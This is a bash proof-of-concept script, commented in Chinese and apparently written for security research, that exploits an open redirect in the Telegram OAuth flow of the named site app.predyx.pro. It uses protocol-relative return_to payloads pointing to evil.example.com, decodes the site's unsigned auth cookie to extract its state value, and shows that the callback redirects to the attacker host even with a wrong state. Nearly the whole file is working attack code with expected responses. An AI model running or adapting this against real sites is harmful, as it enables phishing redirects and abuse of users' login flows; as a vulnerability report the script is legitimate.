#!/usr/bin/env bash
# app.predyx.pro Telegram OAuth 回调开放重定向：return_to 协议相对 URL 绕过同源归一化
# 零账号；必须 --noproxy '*'（本机有平台代理/mitm 时否则拿到假响应）
set -u
T='https://app.predyx.pro'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# 有效载荷（三者等价）：//evil.example.com/x2   ///evil.example.com/x2   /\evil.example.com/x2
EVIL='//evil.example.com/x2'
# 对照阴性：https://evil.example.com/x 会被服务端归一化为站点内 /events
NEG='https://evil.example.com/x'

JAR=$(mktemp); H1=$(mktemp); H2=$(mktemp)

echo '== [1] start：平台代理/直连都要看 Set-Cookie 里的 returnTo =='
curl -sS --noproxy '*' -A "$UA" -c "$JAR" -D "$H1" -o /dev/null \
  --get --data-urlencode "return_to=$EVIL" "$T/api/auth/telegram/start"
grep -iE '^(HTTP/|location:|set-cookie: predyx_telegram_auth)' "$H1"
# 期望：HTTP/2 307
#       location: https://oauth.telegram.org/auth?response_type=code&client_id=...&redirect_uri=...
#       set-cookie: predyx_telegram_auth=eyJzdGF0ZSI6...; Path=/; Max-Age=600; HttpOnly; SameSite=lax

echo
echo '== [2] 解 cookie（base64 JSON，无签名，可直接改 returnTo）=='
COOKIE=$(awk '/predyx_telegram_auth/{print $7}' "$JAR" | tail -1)
echo "cookie=$COOKIE"
python3 - "$COOKIE" <<'PY'
import base64, json, sys
v = sys.argv[1]
v += '=' * (-len(v) % 4)
print(json.dumps(json.loads(base64.urlsafe_b64decode(v)), ensure_ascii=False, indent=2))
# 期望 returnTo == "//evil.example.com/x2"（原样落地，未归一化）
PY

STATE=$(python3 - "$COOKIE" <<'PY'
import base64, json, sys
v = sys.argv[1]; v += '=' * (-len(v) % 4)
print(json.loads(base64.urlsafe_b64decode(v))['state'])
PY
)
echo "state=$STATE"

echo
echo '== [3] callback：任意 code + cookie 里的 state → 307 外跳 =='
curl -sS --noproxy '*' -A "$UA" -b "$JAR" -D "$H2" -o /dev/null \
  "$T/api/auth/telegram/callback?code=abc&state=$STATE"
grep -iE '^(HTTP/|location:|set-cookie: predyx_telegram_auth)' "$H2"
# 期望：HTTP/2 307
#       location: https://evil.example.com/x2?auth_error=telegram_token
#       set-cookie: predyx_telegram_auth=; Path=/; Max-Age=0

echo
echo '== [4] state 错值 → 照样外跳，证明重定向不受 state 校验约束 =='
curl -sS --noproxy '*' -A "$UA" -b "$JAR" -D "$H2" -o /dev/null \
  "$T/api/auth/telegram/callback?code=abc&state=WRONGSTATEWRONGSTATEWRONGSTATE12"
grep -iE '^(HTTP/|location:)' "$H2"
# 期望：HTTP/2 307  location: https://evil.example.com/x2?auth_error=telegram_state

echo
echo '== [5] 对照：绝对 URL 被归一化（应只落到站内 /events）=='
curl -sS --noproxy '*' -A "$UA" -c "$JAR" -D "$H1" -o /dev/null \
  --get --data-urlencode "return_to=$NEG" "$T/api/auth/telegram/start"
COOKIE=$(awk '/predyx_telegram_auth/{print $7}' "$JAR" | tail -1)
python3 - "$COOKIE" <<'PY'
import base64, json, sys
v = sys.argv[1]; v += '=' * (-len(v) % 4)
print("normalized returnTo =", json.loads(base64.urlsafe_b64decode(v)).get('returnTo'))
# 期望 "/events" —— 说明只拦了绝对 URL，协议相对形态是绕过的关键
PY

rm -f "$JAR" "$H1" "$H2"